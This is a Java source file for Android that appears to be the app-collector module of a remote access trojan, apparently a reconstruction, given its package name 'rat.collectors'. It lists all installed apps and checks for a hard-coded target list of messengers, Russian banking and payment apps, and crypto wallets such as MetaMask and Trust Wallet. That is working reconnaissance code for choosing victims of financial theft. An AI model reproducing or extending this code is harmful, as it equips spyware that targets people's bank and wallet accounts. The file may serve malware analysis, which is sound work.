package com.reconstruction.rat.collectors;

import android.content.Context;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.List;

public final class AppsCollector {

    private AppsCollector() {
    }

    public static JSONArray installed(Context context) {
        JSONArray array = new JSONArray();
        PackageManager pm = context.getPackageManager();
        List<ApplicationInfo> apps = pm.getInstalledApplications(PackageManager.GET_META_DATA);
        for (ApplicationInfo info : apps) {
            try {
                JSONObject item = new JSONObject();
                item.put("package", info.packageName);
                item.put("label", String.valueOf(pm.getApplicationLabel(info)));
                item.put("system", (info.flags & ApplicationInfo.FLAG_SYSTEM) != 0);
                item.put("enabled", info.enabled);
                array.put(item);
            } catch (Exception ignored) {
            }
        }
        return array;
    }

    public static JSONArray interesting(Context context) {
        String[] targets = {
                "org.telegram.messenger", "com.whatsapp", "com.viber.voip",
                "com.instagram.android", "com.facebook.katana",
                "com.qiwi.wallet", "ru.sberbankmobile", "com.idamob.tinkoff.android",
                "com.wallet.crypto.trustapp", "io.metamask"
        };
        JSONArray array = new JSONArray();
        PackageManager pm = context.getPackageManager();
        for (String pkg : targets) {
            try {
                pm.getPackageInfo(pkg, 0);
                array.put(pkg);
            } catch (Exception ignored) {
            }
        }
        return array;
    }
}
